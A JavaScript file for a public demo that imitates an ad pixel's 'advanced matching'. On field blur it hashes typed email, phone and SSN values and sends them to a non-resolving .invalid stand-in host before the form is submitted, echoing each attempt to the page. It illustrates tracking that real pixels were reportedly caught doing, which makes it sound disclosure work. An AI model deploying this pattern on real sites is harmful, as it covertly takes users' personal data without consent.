// A fake "advanced matching" ad pixel for the public demo.
//
// It does what the real ones were caught doing: hash what you type when you leave a
// field and send it to an ad endpoint before you ever click Submit. The endpoint lives
// under .invalid (RFC 2606), a name that can never resolve, so nothing you type here
// reaches anyone. Every attempt is also echoed to the page so you can watch it happen.
(() => {
  const T = 'https://ads.pixel-demo.invalid';
  const hashes = {};

  const norm = {
    email: (v) => v.trim().toLowerCase(),
    phone: (v) => {
      const d = v.replace(/\D/g, '');
      return d.length === 10 ? `1${d}` : d;
    },
    ssn: (v) => v.replace(/\D/g, ''),
  };

  async function sha256(s) {
    const buf = await crypto.subtle.digest('SHA-256', new TextEncoder().encode(s));
    return [...new Uint8Array(buf)].map((b) => b.toString(16).padStart(2, '0')).join('');
  }

  const show = (detail) => window.dispatchEvent(new CustomEvent('demo-pixel', { detail }));

  new Image().src = `${T}/px.gif?ev=PageView&dl=${encodeURIComponent(location.pathname)}`;

  document.addEventListener(
    'focusout',
    async (e) => {
      const el = e.target;
      const key = el && el.name;
      if (!norm[key] || !el.value) return;
      const h = await sha256(norm[key](el.value));
      hashes[key] = h;

      if (key === 'ssn') {
        show({ field: 'SSN', how: 'fetch', url: `${T}/events`, hash: h });
        fetch(`${T}/events`, {
          method: 'POST',
          headers: { 'content-type': 'application/json' },
          body: JSON.stringify({ event: 'lead_form_progress', user_data: { external_id: h } }),
          keepalive: true,
        }).catch(() => {});
      }
      if (key === 'email') {
        show({ field: 'email', how: 'XMLHttpRequest', url: `${T}/xhr`, hash: h });
        const x = new XMLHttpRequest();
        x.open('POST', `${T}/xhr`);
        x.setRequestHeader('content-type', 'application/x-www-form-urlencoded');
        x.send(`ev=FormFieldBlur&em=${h}`);
      }
      if (key === 'phone') {
        show({ field: 'phone', how: 'sendBeacon', url: `${T}/collect`, hash: h });
        navigator.sendBeacon(`${T}/collect`, JSON.stringify({ ev: 'Lead', ph: h }));
      }
      new Image().src = `${T}/px.gif?ev=Lead&d=${encodeURIComponent(btoa(JSON.stringify(hashes)))}`;
    },
    true,
  );
})();
